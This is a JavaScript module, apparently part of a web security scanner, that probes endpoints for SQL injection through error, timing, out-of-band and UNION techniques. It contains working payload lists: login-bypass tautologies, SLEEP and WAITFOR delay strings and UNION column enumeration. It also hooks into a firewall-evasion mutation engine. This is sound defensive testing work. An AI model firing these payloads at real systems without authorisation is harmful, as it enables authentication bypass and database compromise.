// backend/src/tests/sqlTest.js — Precision Hardened
// Complete SQL Injection detection: Error-based, Differential Time-based, OAST blind, Union-based
// Tests all injection points: URL params, POST body, JSON, HTTP headers
import axios from 'axios';
import { sendWithMutations } from '../engines/mutationEngine.js';

const DB_ERROR_PATTERNS = [
    { db: 'MySQL', patterns: [/SQL syntax.*MySQL/i, /Warning.*mysql_/i, /MySqlClient\./i, /com\.mysql\.jdbc/i] },
    { db: 'PostgreSQL', patterns: [/PostgreSQL.*ERROR/i, /Warning.*pg_/i, /Npgsql\./i, /org\.postgresql/i] },
    { db: 'MSSQL', patterns: [/Driver.*SQL.*Server/i, /OLE DB.*SQL Server/i, /SQLServer JDBC/i, /SqlException/i, /Unclosed quotation mark/i] },
    { db: 'Oracle', patterns: [/Oracle error/i, /Oracle.*Driver/i, /Warning.*oci_/i, /ORA-\d{5}/i] },
    { db: 'SQLite', patterns: [/sqlite3\.OperationalError/i, /SQLITE_ERROR/i, /SQLite\/JDBCDriver/i] }
];

const ERROR_PAYLOADS = ["'", "''", "' OR '1'='1", "' OR '1'='1' --", "' OR 1=1--", "admin' or 1=1--", "1' AND '1'='2", "admin' --", "\" OR \"1\"=\"1", "') OR ('1'='1", "' or ''='"];
const UNION_PAYLOADS_PREFIX = "' UNION SELECT ";

// Statistical time tests: (Delay1=5s, Delay2=8s, NegativeControl=benign/instant)
const TIME_TEST_VECTORS = [
    { d1: "' AND SLEEP(5)--", d2: "' AND SLEEP(8)--", neg: "' AND 1=2 AND SLEEP(5)--", db: 'MySQL' },
    { d1: "' AND pg_sleep(5)--", d2: "' AND pg_sleep(8)--", neg: "' AND 1=2 AND pg_sleep(5)--", db: 'PostgreSQL' },
    { d1: "'; WAITFOR DELAY '00:00:05'--", d2: "'; WAITFOR DELAY '00:00:08'--", neg: "'; IF 1=2 WAITFOR DELAY '00:00:05'--", db: 'MSSQL' }
];

const INJECTABLE_HEADERS = ['User-Agent', 'Referer', 'X-Forwarded-For', 'X-Forwarded-Host', 'Cookie'];

export async function testSQLInjection(endpoint, options = {}) {
    const findings = [];
    const aggressive = options.aggressive || false;
    const oastClient = options.oastClient || null;
    const timeout = options.timeout || 10000;

    const injectionPoints = getInjectionPoints(endpoint, aggressive);

    for (const point of injectionPoints) {
        // 1. Error-based detection
        const errorFinding = await testErrorBased(endpoint, point, timeout, options);
        if (errorFinding) { findings.push(errorFinding); continue; }

        // 2. Statistical Time-based blind detection (if aggressive)
        if (aggressive) {
            const timeFinding = await testTimeBased(endpoint, point, timeout, options);
            if (timeFinding) { findings.push(timeFinding); continue; }
        }

        // 3. OAST-based blind detection
        if (oastClient && point.type !== 'header') {
            const oastFinding = await testOASTBased(endpoint, point, oastClient, options);
            if (oastFinding) { findings.push(oastFinding); continue; }
        }

        // 4. Union-based detection (if aggressive)
        if (aggressive) {
            const unionFinding = await testUnionBased(endpoint, point, timeout, options);
            if (unionFinding) { findings.push(unionFinding); continue; }
        }
    }

    return findings;
}

function getInjectionPoints(endpoint, aggressive = false) {
    const points = [];
    if (endpoint.parameters && typeof endpoint.parameters === 'object') {
        const isPost = (endpoint.method || '').toUpperCase() === 'POST';
        for (const [param, meta] of Object.entries(endpoint.parameters)) {
            const pointType = (meta && meta.in === 'body') || isPost ? 'body' : 'query';
            points.push({ type: pointType, name: param });
        }
    }
    try {
        const urlObj = new URL(endpoint.url);
        const segments = urlObj.pathname.split('/').filter(Boolean);
        segments.forEach((seg, idx) => {
            if (/^\d+$/.test(seg) || /^[a-f0-9-]{36}$/i.test(seg)) {
                points.push({ type: 'path', name: `path_segment_${idx}`, index: idx, original: seg });
            }
        });
    } catch { /* ignore */ }
    if (aggressive) {
        for (const header of INJECTABLE_HEADERS) {
            points.push({ type: 'header', name: header });
        }
    }
    return points;
}

async function testErrorBased(endpoint, point, timeout, options) {
    for (const payload of ERROR_PAYLOADS) {
        try {
            const resp = await sendInjected(endpoint, point, payload, timeout, true, options);
            if (!resp) continue;
            
            if (resp._evasionExhausted) {
                return buildFinding(endpoint, point, payload, 'WAF Blocked (Error-Based)', 'Unknown', 'INFO', 0.0, 100, [
                    { type: 'REQUEST', title: 'WAF Blocked Payload', content: `Injection Point: ${point.type}:${point.name}\nOriginal Payload: ${payload}` },
                    { type: 'LOG', title: 'Evasion Exhausted', content: `The WAF actively blocked this request. The engine attempted all 8 mutation levels up to '${resp._evasionName}' but could not bypass the firewall.` }
                ]);
            }

            // Auth-Bypass Detection: Check if SQL payload bypassed login/authentication
            const isAuthOrLogin = endpoint.url.toLowerCase().includes('login') || 
                                  endpoint.url.toLowerCase().includes('auth') || 
                                  endpoint.url.toLowerCase().includes('signin');
            if (isAuthOrLogin && (payload.includes('1=1') || payload.includes('--') || payload.includes("' OR '"))) {
                const location = (resp.headers?.location || '').toLowerCase();
                const setCookie = ((resp.headers && resp.headers['set-cookie']) || []).join('; ');
                const isAuthRedirect = location.includes('main') || location.includes('account') || location.includes('dashboard') || location.includes('admin') || location.includes('home') || location.includes('portal');
                const hasSessionCookie = setCookie.toLowerCase().includes('account') || setCookie.toLowerCase().includes('session') || setCookie.toLowerCase().includes('auth');
                
                if (point.type !== 'header' && (resp.status === 302 || resp.status === 301) && isAuthRedirect) {
                    const evidence = [
                        { type: 'REQUEST', title: 'SQL Auth Bypass Payload', content: `Endpoint: ${endpoint.method || 'POST'} ${endpoint.url}\nInjection Point: ${point.type}:${point.name}\nPayload: ${resp._mutatedPayload || payload}` },
                        { type: 'RESPONSE', title: 'Authentication Bypassed', content: `Status: ${resp.status}\nRedirect: ${resp.headers.location || 'None'}\nSet-Cookie: ${setCookie || 'None'}\nServer authenticated the session using Boolean/Tautology SQL Injection.` }
                    ];
                    return buildFinding(endpoint, point, payload, 'Auth-Bypass', 'Generic SQL', 'CRITICAL', 9.8, 99, evidence);
                }
            }

            const body = typeof resp.data === 'string' ? resp.data : JSON.stringify(resp.data);
            for (const { db, patterns } of DB_ERROR_PATTERNS) {
                if (patterns.some(p => p.test(body))) {
                    let evidence = [
                        { type: 'REQUEST', title: 'SQL Injection Test', content: `Injection Point: ${point.type}:${point.name}\nPayload: ${resp._mutatedPayload || payload}` },
                        { type: 'RESPONSE', title: 'SQL Error Detected', content: `Database: ${db}\nStatus: ${resp.status}\nSQL error pattern matched in response body` }
                    ];
                    if (resp._evasionLevel) {
                        evidence.push({ type: 'LOG', title: 'WAF Evasion Successful', content: `Bypassed WAF using Level ${resp._evasionLevel}: ${resp._evasionName}` });
                    }
                    return buildFinding(endpoint, point, payload, 'Error-Based', db, 'CRITICAL', 9.8, 98, evidence);
                }
            }
        } catch { /* continue */ }
    }
    return null;
}

async function testTimeBased(endpoint, point, timeout, options) {
    // Measure baseline latency first
    let baselineTime = 200;
    try {
        const bStart = Date.now();
        await sendInjected(endpoint, point, 'secora_ping', 8000, false, options);
        baselineTime = Date.now() - bStart;
    } catch {
        baselineTime = 250;
    }

    for (const test of TIME_TEST_VECTORS) {
        try {
            // Step 1: Probe Delay 1 (5s)
            const start1 = Date.now();
            await sendInjected(endpoint, point, test.d1, 12000, options.aggressive, options);
            const elapsed1 = Date.now() - start1;

            // Must experience at least 4.5s latency to be considered a candidate
            if (elapsed1 >= 4500) {
                // Step 2: Confirmation Probe Delay 2 (8s) - must scale
                const start2 = Date.now();
                await sendInjected(endpoint, point, test.d2, 16000, options.aggressive, options);
                const elapsed2 = Date.now() - start2;

                if (elapsed2 >= 7200) {
                    // Step 3: Negative Control Probe - condition is false (must return quickly)
                    const startNeg = Date.now();
                    await sendInjected(endpoint, point, test.neg, 8000, options.aggressive, options);
                    const elapsedNeg = Date.now() - startNeg;

                    if (elapsedNeg < 3000) {
                        return buildFinding(endpoint, point, test.d1, 'Time-Based Blind', test.db, 'HIGH', 8.6, 98, [
                            { type: 'REQUEST', title: 'Time Delay Probe 1 (5s)', content: `Injection Point: ${point.type}:${point.name}\nPayload: ${test.d1}\nObserved Latency: ${elapsed1}ms (Baseline: ${baselineTime}ms)` },
                            { type: 'REQUEST', title: 'Time Scaling Probe 2 (8s)', content: `Payload: ${test.d2}\nObserved Latency: ${elapsed2}ms` },
                            { type: 'RESPONSE', title: 'Negative Control Verification', content: `Negative condition '${test.neg}' returned in ${elapsedNeg}ms, verifying true conditional execution. Database: ${test.db}` }
                        ]);
                    }
                }
            }
        } catch { /* continue */ }
    }
    return null;
}

async function testOASTBased(endpoint, point, oastClient, options) {
    const result = await oastClient.injectAndVerify({
        testType: 'sqli',
        context: `${point.type}:${point.name}`,
        injector: async (oast) => {
            for (const [dbName, payload] of Object.entries(oast.payloads)) {
                try { await sendInjected(endpoint, point, payload, 8000, options.aggressive, options); } catch { /* continue */ }
            }
        },
        timeout: 8000
    });
    if (result) {
        return buildFinding(endpoint, point, 'OAST DNS/HTTP Callback', 'OAST Blind', 'Unknown', 'CRITICAL', 9.8, 99, result.evidence);
    }
    return null;
}

async function testUnionBased(endpoint, point, timeout, options) {
    if (point.type === 'header') return null;
    for (let cols = 1; cols <= 10; cols++) {
        const nulls = Array(cols).fill('NULL').join(',');
        const payload = `${UNION_PAYLOADS_PREFIX}${nulls}--`;
        try {
            const resp = await sendInjected(endpoint, point, payload, timeout, true, options);
            if (!resp) continue;
            
            if (resp._evasionExhausted) {
                return buildFinding(endpoint, point, payload, 'WAF Blocked (Union-Based)', 'Unknown', 'INFO', 0.0, 100, [
                    { type: 'REQUEST', title: 'WAF Blocked Payload', content: `Injection Point: ${point.type}:${point.name}\nOriginal Payload: ${payload}` },
                    { type: 'LOG', title: 'Evasion Exhausted', content: `The WAF actively blocked this request. The engine attempted all 8 mutation levels up to '${resp._evasionName}' but could not bypass the firewall.` }
                ]);
            }

            const body = typeof resp.data === 'string' ? resp.data : JSON.stringify(resp.data);
            const hasError = DB_ERROR_PATTERNS.some(({ patterns }) => patterns.some(p => p.test(body)));
            if (!hasError && resp.status === 200) {
                return buildFinding(endpoint, point, payload, 'Union-Based', 'Unknown', 'CRITICAL', 9.8, 85, [
                    { type: 'REQUEST', title: 'Union-Based SQLi', content: `Injection Point: ${point.type}:${point.name}\nPayload: ${resp._mutatedPayload || payload}\nColumns: ${cols}` },
                    { type: 'RESPONSE', title: 'Union Query Accepted', content: `Status: ${resp.status}\nThe UNION SELECT with ${cols} columns returned a valid response without SQL errors.` }
                ]);
            }
        } catch { /* continue */ }
    }
    return null;
}

async function sendInjected(endpoint, point, payload, timeout, aggressive, options = {}) {
    const requestFn = async (currentPayload, evasiveHeaders = {}, requestOptions = {}) => {
        const headers = { 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36', ...evasiveHeaders };
        
        if (options.scanId) {
            headers['X-Secora-Trace'] = `${options.scanId}:${endpoint.assetId}:${endpoint.id}:sqli`;
        }

        try {
            if (point.type === 'query') {
                const testUrl = new URL(endpoint.url);
                if (requestOptions.hpp) {
                    testUrl.searchParams.append(point.name, requestOptions.hppParts.part1);
                    testUrl.searchParams.append(point.name, requestOptions.hppParts.part2);
                } else {
                    testUrl.searchParams.set(point.name, currentPayload);
                }
                return await axios.get(testUrl.toString(), { timeout, headers, validateStatus: () => true, maxRedirects: 3 });
            } else if (point.type === 'body') {
                const postData = new URLSearchParams();
                if (endpoint.parameters && typeof endpoint.parameters === 'object') {
                    for (const p of Object.keys(endpoint.parameters)) {
                        postData.append(p, p === point.name ? currentPayload : 'test');
                    }
                } else {
                    postData.append(point.name, currentPayload);
                }
                headers['Content-Type'] = 'application/x-www-form-urlencoded';
                return await axios.post(endpoint.url, postData.toString(), {
                    timeout,
                    headers,
                    validateStatus: () => true,
                    maxRedirects: 0
                });
            } else if (point.type === 'header') {
                headers[point.name] = currentPayload;
                return await axios.get(endpoint.url, { timeout, headers, validateStatus: () => true, maxRedirects: 3 });
            } else if (point.type === 'path') {
                const urlObj = new URL(endpoint.url);
                const segments = urlObj.pathname.split('/').filter(Boolean);
                segments[point.index] = encodeURIComponent(currentPayload);
                urlObj.pathname = '/' + segments.join('/');
                return await axios.get(urlObj.toString(), { timeout, headers, validateStatus: () => true, maxRedirects: 3 });
            }
        } catch { return null; }
    };
    
    return await sendWithMutations(payload, requestFn, aggressive, endpoint.url);
}

function buildFinding(endpoint, point, payload, technique, db, severity, cvss, confidence, evidence) {
    return {
        assetId: endpoint.assetId, endpointId: endpoint.id,
        title: `SQL Injection (${technique})`,
        description: `The ${point.type} parameter '${point.name}' is vulnerable to ${technique} SQL injection.${db !== 'Unknown' ? ` Database: ${db}.` : ''} Injection point: ${point.type}.`,
        category: 'INJECTION', severity, cvss, owasp: 'A03:2021', cwe: 'CWE-89',
        remediation: 'Use parameterized queries (prepared statements) for all database operations. Never concatenate user input into SQL queries. Implement input validation and use an ORM.',
        references: ['https://owasp.org/www-project-top-ten/2017/A1_2017-Injection', 'https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html'],
        detectedBy: 'sql-injection-engine', confidence,
        evidence: evidence || []
    };
}

export default testSQLInjection;
